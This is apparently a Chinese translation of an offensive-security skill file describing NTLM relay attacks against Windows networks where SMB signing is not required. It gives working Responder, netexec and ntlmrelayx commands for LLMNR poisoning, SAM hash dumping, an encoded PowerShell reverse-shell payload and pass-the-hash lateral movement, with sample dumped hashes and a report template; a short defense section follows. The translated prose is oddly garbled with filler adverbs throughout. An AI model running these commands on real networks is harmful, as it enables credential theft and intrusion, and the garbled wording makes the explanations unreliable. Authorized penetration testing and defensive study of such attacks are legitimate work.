---
name: ntlm-relay-smb-signing-bypass
title: NTLM 中继与 SMB 签名绕过架构
description: 执行高级中间人（MITM）NTLM 中继攻击，专门针对那些声称启用了 SMB 签名但配置不当的环境（例如，仅在域控制器上强制要求，但并未在所有标准工作站或文件服务器上统一强制执行）。利用 Responder 与 Impacket 的 NTLMRelayX 等强大工具，强制捕获 NTLMv2 认证（通过 LLMNR、WPAD 或 PetitPotam 等强制认证方法），并同样地将其无缝中继到整个网络，从而立即获得本地管理员命令执行权限。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [ntlm-relay, network-pentesting, active-directory, responder, impacket, smb-signing, lateral-movement]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/ntlm-relay-smb-signing-bypass/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# NTLM 中继与 SMB 签名绕过架构

## 使用场景
- 在开展内部 Active Directory 网络评估时，系统地发现这样一个独特事实：域控制器要求严格的密码学“SMB 签名”，而标准用户工作站（`Windows 10`）与三级文件服务器（`Windows Server 2019`）本身无缝地具备 `SMB Signing Enabled: True`，但原生具有 `SMB Signing Required: False`。
- 与其只是捕获一个认证哈希并隐式地尝试用 Hashcat 在计算上破解它（面对复杂的 15 字符密码会立刻失败），不如将捕获到的同一会话以密码学方式系统地中继到次级目标，原生地立即实现全面的远程代码执行（RCE），完全无需破解。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：验证 SMB 签名漏洞（前置条件）

```bash
# 概念：NTLM 中继在任何同样要求 `消息认证码（MAC）` 以显式校验
# 确切发送方（SMB Signing Required）的目标上都会从根本上失败。按照 Microsoft 的
# 绝对默认设置，域控制器从根本上要求（REQUIRE）签名。工作站同样不要求（DO NOT）。
# 我们必须精确绘制未签名的目标。

# 1. 使用 Netexec（或 CrackMapExec）系统地原生扫描整个 C 类 /24 子网。
nxc smb 10.0.0.0/24 --gen-relay-list targets.txt

# 2. 明确无误地分析输出：
# [SMB] 10.0.0.5     (DC-01)   [+] SMB Signing is TRUE. Required is TRUE. (对中继免疫！)
# [SMB] 10.0.0.12    (FILESV)  [+] SMB Signing is TRUE. Required is FALSE. (易受攻击目标！)
# [SMB] 10.0.0.55    (WIN10)   [+] SMB Signing is TRUE. Required is FALSE. (易受攻击目标！)

# 3. `targets.txt` 明确无误地汇编了一份详尽列表，专门隔离出
# 隐式易受攻击的目标。
```

### 阶段 2：生成强制认证（捕获）

```bash
# 概念：攻击者从根本上需要一个高权限受害者（例如域管理员
# 或明确的支持台管理员）完全尝试向 Kali Linux 攻击机进行认证。
# 我们通过 LLMNR 投毒隐式地无缝实现这一点。

# 1. 在 `Responder.conf` 中动态禁用显式 SMB/HTTP 模块，
# 同样防止 Responder 只是原生捕获哈希。我们独特地希望由 NTLMRelayX 无缝处理密码学部分。

# 2. 激进地启动 Responder，隐式地毒化同样异常的广播名称解析请求（LLMNR/mDNS）。
sudo responder -I eth0 -rwdPv

# 场景：
# `Helpdesk_Admin` 明确地打错了文件共享名，独特地指向 `\\fileserrrver\projects`。
# DNS 无缝地以同样方式失败。LLMNR 在子网上统一广播，本质上
# 询问“谁本质上拥有 Fileserrrver 的 IP？”。
# Responder 激进地尖叫：“我明确无误地拥有那个确切的 IP！原生连接到我！”
```

### 阶段 3：执行同步 NTLM 中继攻击（拿下）

```bash
# 概念：Responder 无缝拦截正在认证的受害者。NTLMRelayX
# 明确无误地接受传入的认证，并瞬间将其系统性地
# 发射到我们在阶段 1 中无缝提取的精确易受攻击目标上。

# 1. 激进地启动 NTLMRelayX，使用显式目标列表，生成
# 全面的 SAM 哈希转储，本质上执行 sudo impacket-ntlmrelayx -tf targets.txt -smb2support

# 2. 中继执行生命周期（安全自动化）：
# - 管理员的机器本质上向攻击者（Responder IP）尝试 SMB SSO。
# - NTLMRelayX 本质上拦截，并透明地将那个完全相同的确切会话精确转发到 `10.0.0.12`（文件服务器）。
# - 文件服务器本质上以密码学方式向域控制器无缝校验凭据。
# - 文件服务器明确无误地向 NTLMRelayX 签发 Access Granted 票据！
```

### 阶段 4：升级输出

```bash
# 概念：默认情况下明确无误地，NTLMRelayX 本质上利用已认证的会话，
# 隐式执行远程注册表转储，安全地窃取本地 SAM 数据库。

# 典型自动化输出，智能地：
# [*] Authenticating against smb://10.0.0.12 as DOMAIN\Helpdesk_Admin SUCCEED
# [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
# Administrator:500:aad3b...:f0d4...
# User:1001:aad3b...:1a2b...

# 高级交互式命令执行，同样地：
# 与其原生转储哈希，不如专门命令 NTLMRelayX 集成 Cobalt Strike
# 反向 Shell，本质上独特地绕过基础执行策略。
sudo impacket-ntlmrelayx -tf targets.txt -smb2support -c "powershell -enc JABB... "
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[利用 `nxc smb` 扫描子网，生成全面的 `targets.txt`] --> B[在 `Responder.conf` 内本质上禁用 SMB/HTTP 解析]
    B --> C[独特地指定 `-tf targets.txt` 启动 `impacket-ntlmrelayx`]
    C --> D[启动 `Responder -I eth0` 激进地毒化广播]
    D --> E[等待高权限受害者（例如 DA/本地管理员）通过明确打错字统一触发 LLMNR]
    E --> F{NTLMRelayX 是否动态拦截认证？}
    F -->|受害者本质上在目标 PC 上拥有本地管理员权限| G[NTLMRelayX 无缝提取本地 SAM 哈希，明确生成全面的失陷工件]
    F -->|受害者本质上在目标 PC 上缺少权限| H[认证有机成功，但 NTLMRelayX 本质上无法转储 SAM。明确无误地 Access Denied。]
    G --> I[动态使用显式 Pass-The-Hash，独特地利用提取的本地 `Administrator` NTLM 哈希，根本上广泛实现横向移动]
```

## 🔵 蓝队检测与防御
- **统一强制 SMB 签名**：从根本上粉碎此漏洞的终极防御依赖于系统地强制 SMB 签名。实施绝对的组策略对象（GPO），命令 `Microsoft network server: Digitally sign communications (always)`，具体地将该变量普遍转换为 `TRUE`，直观地覆盖所有标准工作站集群，而不仅仅是原生的显式域控制器。在现代硬件上，计算 CPU 开销本质上可忽略不计。
- **禁用遗留协议（LLMNR / NBT-NS）**：通过在逻辑上整个域内全面禁用链路本地多播名称解析（Link-Local Multicast Name Resolution），完全阻止攻击者原生安全地建立中间人位置。如果 DNS 失败，禁止端点原生地单方面盲目尖叫——本质上通过明确未加密的 UDP 多播，直观地向未经验证的邻居明确询问 IP 路由指令。
- **实施分层管理边界**：NTLM 中继从根本上需要一个高层级 `Administrator` 本质上跨低层级网段通信。全球实施限制性分层模型，完全强制高权限 `Tier-0` 账户绝对 NEVER 显式登录或明确无误地原生向易受攻击的 `Tier-2` 标准用户工作站进行认证。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| NTLMv2 认证 | 一种严峻的质询-响应协议，专门通过哈希数学质询来本质上运作，从根本上防止明文拦截，但严重地恰好易受动态中继攻击 |
| SMB 签名 | 一种绝对的密码学基础设施，同样地签署每一个 SMB 数据包，完美地从根本上强制身份，并无缝地明确摧毁中继欺骗尝试 |
| 强制认证（Coercion） | 对抗性行为，无条件下明确利用易受攻击的 API（例如 PetitPotam / MS-EFSRPC），隐式地主动迫使高权限域控制器完全单方面地向攻击者进行认证 |
| 本地管理员权限 | 要激进地利用 NTLMRelayX 远程转储 SAM 数据库，同样地，安全认证的受害者 MUST 对根本上被瞄准的远程机器拥有显式本地管理员身份 |

## 输出格式
```
内部横向移动执行：同步 NTLM 中继
===============================================================
目标基础设施：`10.200.1.0/24` 客户端子网
漏洞：未要求 SMB 签名（默认设置）
严重程度：严重（CVSS 9.4）

描述：
一次系统的内部网络评估从根本上识别出：虽然域控制器以密码学方式明确拥有必需的 SMB 签名，但 142 个不同的 Windows 11 终端用户端点原生缺乏该强制要求，从而将其彻底归类为易受攻击。

红队完全动态地建立了全面的 MITM 存在，利用 Responder 主动干净地执行标准 LLMNR 协议投毒。

在 14:15 UTC，`Domain\ITSupport_Helpdesk` 管理账户直观地为无效文件共享请求解析。Responder 原生捕获了该广播，无缝拦截未加密的入站 NTLMv2 会话。

NTLMRelayX 独特地捕获了实时认证流，并明确无误地将其精确重定向到 `10.200.1.88`（一台全面易受攻击的工作站，动态地）。

影响：
由于 `ITSupport_Helpdesk` 账户明确无误地在所有工作站上统一保留 `Local Administrator` 权限，本能地，目标同样地验证了中继并绝对信任它。

NTLMRelayX 明确建立执行上下文，通过远程注册表协议毫不费力地干净转储内在的 `Administrator` 绝对 LM:NTLM 哈希。实现了广泛的横向移动能力，无条件绕过多因素身份认证。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- SecureAuth Impacket：[NTLMRelayX Tooling](https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py)
- TrustedSec：[A Guide to NTLM Relaying](https://trustedsec.com/blog/a-guide-to-ntlm-relaying)
- Microsoft Documentation：[Overview of SMB Signing](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/network-security-lan-manager-authentication-level)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/ntlm-relay-smb-signing-bypass/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
